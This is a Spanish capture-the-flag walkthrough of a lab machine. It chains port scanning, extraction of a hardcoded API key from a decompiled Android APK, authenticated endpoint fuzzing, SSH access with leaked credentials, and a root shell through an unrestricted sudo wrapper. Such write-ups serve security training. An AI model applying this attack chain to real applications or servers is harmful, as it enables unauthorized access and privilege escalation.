# Decompile

**Dificultad:** Medio

***

### Reconocimiento

#### 1. Escaneo de puertos y servicios

Se parte de la IP del contenedor (`172.17.0.2`), obtenida del entorno del CTF. Escaneo completo de puertos con Nmap:

```bash
sudo nmap -p- -sS --open --min-rate 1000 -n -vvv -Pn 172.17.0.2 -oG allPorts
```

Resultado:

```
PORT   STATE SERVICE
22/tcp open  ssh
80/tcp open  http
```

Escaneo de versiones y scripts básicos:

```bash
sudo nmap -p22,80 -sVC -vvv 172.17.0.2 -oN targeted
```

Resultado relevante:

```
PORT   STATE SERVICE VERSION
22/tcp open  ssh     OpenSSH 8.9p1 (protocol 2.0)
80/tcp open  http    nginx 1.18.0 (Ubuntu)
|_http-title: InmoHogar · Roomshare Madrid
|_http-server-header: nginx/1.18.0 (Ubuntu)
| http-methods: Supported Methods: GET HEAD
```

Confirmación con `whatweb`:

```bash
whatweb -v http://172.17.0.2
```

```
Status    : 200 OK
Title     : InmoHogar · Roomshare Madrid
HTTPServer: nginx/1.18.0 (Ubuntu)
Plugins   : HTML5, nginx[1.18.0]
```

#### 2. Visita a la web (contenido revelador)

Se accede a `http://172.17.0.2` con el navegador (o `curl`) y se obtiene la página de InmoHogar. El contenido incluye toda la información necesaria para continuar:

```
Aplicacion Android

Ultima version estable: 3.4.2 build 4711 · SHA-256 pending-rotation

Descargar app-release.apk

Si la APK no se instala, prueba a decompilarla. La pista interesante esta en com/inmohogar/roomshare/BuildConfig.java.
Estado del servicio

Backend de reservas: https://booking.internal/v3/ (solo accesible desde la red interna).

El cliente Android autentica contra el backend con la cabecera X-API-Key, definida en BuildConfig.
```

De aquí se extraen tres datos clave:

* El APK está disponible en la raíz del sitio.
* La pista está en `com/inmohogar/roomshare/BuildConfig.java`.
* El backend interno responde al nombre `booking.internal` y usa la cabecera `X-API-Key`.

#### 3. Descarga y descompilación del APK

```bash
wget http://172.17.0.2/app-release.apk
unzip app-release.apk
```

Contenido descomprimido:

```
AndroidManifest.xml
com/inmohogar/roomshare/BuildConfig.class
META-INF/DECOMPIL.SF
META-INF/DECOMPIL.RSA
META-INF/MANIFEST.MF
```

El archivo `.class` se inspecciona con `bat -A` y se descompila (jadx-gui, JD-GUI o decompiler.com). Se obtiene la clase:

```java
public final class BuildConfig {
   public static final boolean DEBUG = false;
   public static final String APPLICATION_ID = "com.inmohogar.roomshare";
   public static final String BUILD_TYPE = "release";
   public static final int VERSION_CODE = 4711;
   public static final String VERSION_NAME = "3.4.2";
   public static final String BOOKING_API_KEY = "BKGVlytSjDihCgXmNPm1cM6QwhRjrT86yJ2sEaf9";
   public static final String BOOKING_BASE_URL = "https://booking.internal/v3/";
   public static final String TENANT_ACCOUNT = "INMO-MAD-PRIMARY";
   public static final String AUTH_HEADER = "X-API-Key";
   public static final String CTF_STAGE1 = "FLAG{stage1_buildconfig_leak_BKGVlytS}";
}
```

**Flag Stage 1 obtenida:**

```
FLAG{stage1_buildconfig_leak_BKGVlytS}
```

Artefactos reutilizables para las siguientes fases:

| Recurso                   | Valor                                      |
| ------------------------- | ------------------------------------------ |
| API Key                   | `BKGVlytSjDihCgXmNPm1cM6QwhRjrT86yJ2sEaf9` |
| Cabecera de autenticación | `X-API-Key`                                |
| Tenant                    | `INMO-MAD-PRIMARY`                         |

#### 4. Configuración del host interno

La web indica que el backend responde a `booking.internal` y que solo es accesible desde la red interna. Como ya conocemos la IP del contenedor (`172.17.0.2`), se añade la entrada a `/etc/hosts` para que el nombre resuelva y nginx sirva el virtual host correcto:

```bash
echo "172.17.0.2  booking.internal" | sudo tee -a /etc/hosts
```

***

### Explotación

#### 1. Enumeración web con la API Key

Con la clave filtrada se realiza fuzzing de rutas en la raíz, inyectando la cabecera `X-API-Key` en cada petición:

```bash
ffuf -c -u http://booking.internal/FUZZ \
     -w /usr/share/wordlists/dirb/common.txt \
     -H "X-API-Key: BKGVlytSjDihCgXmNPm1cM6QwhRjrT86yJ2sEaf9"
```

Hallazgos:

```
about      [Status: 200, Size: 70]
booking    [Status: 301, Size: 178]
```

`booking` redirige con 301. Enumeramos dentro del prefijo `/booking/`:

```bash
ffuf -c -u http://booking.internal/booking/FUZZ \
     -w /usr/share/wordlists/dirb/common.txt \
     -H "X-API-Key: BKGVlytSjDihCgXmNPm1cM6QwhRjrT86yJ2sEaf9"
```

Hallazgo:

```
properties [Status: 200, Size: 376]
```

#### 2. Consulta del endpoint de propiedades

```bash
curl -v -H "X-API-Key: BKGVlytSjDihCgXmNPm1cM6QwhRjrT86yJ2sEaf9" \
     http://booking.internal/booking/properties
```

Respuesta (`HTTP/1.1 200 OK`):

```json
{
  "properties": [
    {"id": "P-001", "address": "Calle Mayor 1, Madrid", "rooms": 3, "monthly_rent_eur": 850},
    {"id": "P-002", "address": "Calle Alcala 100, Madrid", "rooms": 4, "monthly_rent_eur": 1100},
    {"id": "P-003", "address": "Calle Velazquez 50, Madrid", "rooms": 2, "monthly_rent_eur": 720}
  ],
  "_ctf_hint": "Auth OK. Try POST /sessions with tenant_account=INMO-MAD-PRIMARY"
}
```

La propia API filtra la pista del Stage 2: crear una sesión mediante `POST /sessions` con el `tenant_account` extraído del `BuildConfig`.

#### 3. Creación de sesión autenticada (Stage 2)

Las primeras tentativas contra `/sessions` sin el prefijo `/booking/` devuelven `404 Not Found` con cuerpo `not here` (9 bytes):

```bash
curl -v -X POST http://booking.internal/sessions \
     -H "X-API-Key: ..." -H "Content-Type: application/json" \
     -d '{"tenant_account":"INMO-MAD-PRIMARY"}'
# → 404 not here
```

El endpoint correcto es relativo al recurso `/booking/`, coherente con `/booking/properties`:

```bash
curl -v -X POST http://booking.internal/booking/sessions \
     -H "X-API-Key: BKGVlytSjDihCgXmNPm1cM6QwhRjrT86yJ2sEaf9" \
     -H "Content-Type: application/json" \
     -d '{"tenant_account":"INMO-MAD-PRIMARY"}'
```

Respuesta (`HTTP/1.1 201 Created`):

```json
{
  "id": "SES-916C78CCB6404EF2",
  "tenant_account": "INMO-MAD-PRIMARY",
  "property_id": "P-001",
  "reference": "poc-59d552",
  "sessionData": "stage2_accepted_stage2_api_key_accepted_1795302008",
  "status": "open",
  "_ctf_hint": "Auth accepted (Stage 2). Next: SSH user=deploy pwd=c0mpartir-p1s0s"
}
```

**Stage 2 completado.** La respuesta confirma:

* La API Key es válida (`stage2_accepted_stage2_api_key_accepted_...`).
* Se obtiene el ID de sesión `SES-916C78CCB6404EF2`.
* Se reciben credenciales SSH para el Stage 3.

Artefactos obtenidos:

| Recurso        | Valor                  |
| -------------- | ---------------------- |
| Usuario SSH    | `deploy`               |
| Contraseña SSH | `c0mpartir-p1s0s`      |
| Session ID     | `SES-916C78CCB6404EF2` |

***

### Escalada de privilegios

#### 1. Acceso inicial por SSH

Con las credenciales del Stage 2:

```bash
ssh deploy@booking.internal
# password: c0mpartir-p1s0s
```

Usuario sin privilegios, sin grupos especiales (`docker`, `lxd`, etc.).

#### 2. Enumeración de sudo

```bash
sudo -l
```

Salida:

```
Matching Defaults entries for deploy on 20304f953c13:
    env_reset, mail_badpass, secure_path=... use_pty

User deploy may run the following commands on 20304f953c13:
    (root) NOPASSWD: /opt/decompile/ssh/privesc/manage-svc
    (ALL) NOPASSWD: /usr/local/bin/restart-booking-gw
```

Dos vectores candidatos. El primero (`manage-svc`) permite ejecución directa como root; el segundo reinicia el gateway de booking (no explotado, pero potencialmente útil si se modifica algo que el script invoque).

#### 3. Análisis de `manage-svc`

```bash
sudo /opt/decompile/ssh/privesc/manage-svc
# usage: manage-svc <action>

sudo /opt/decompile/ssh/privesc/manage-svc help
# → imprime la ayuda de bash (¡no valida la acción!)

sudo /opt/decompile/ssh/privesc/manage-svc id
# → uid=0(root) gid=0(root) groups=0(root)
```

El wrapper no aplica allowlist: ejecuta el argumento recibido con `exec "$@"` (o `bash -c "$@"`). Al invocarse vía `sudo`, el comando hereda el **euid 0**. Es equivalente a un `sudo bash` disfrazado.

#### 4. Shell root

```bash
sudo /opt/decompile/ssh/privesc/manage-svc bash
whoami
# root
id
# uid=0(root) gid=0(root) groups=0(root)
```
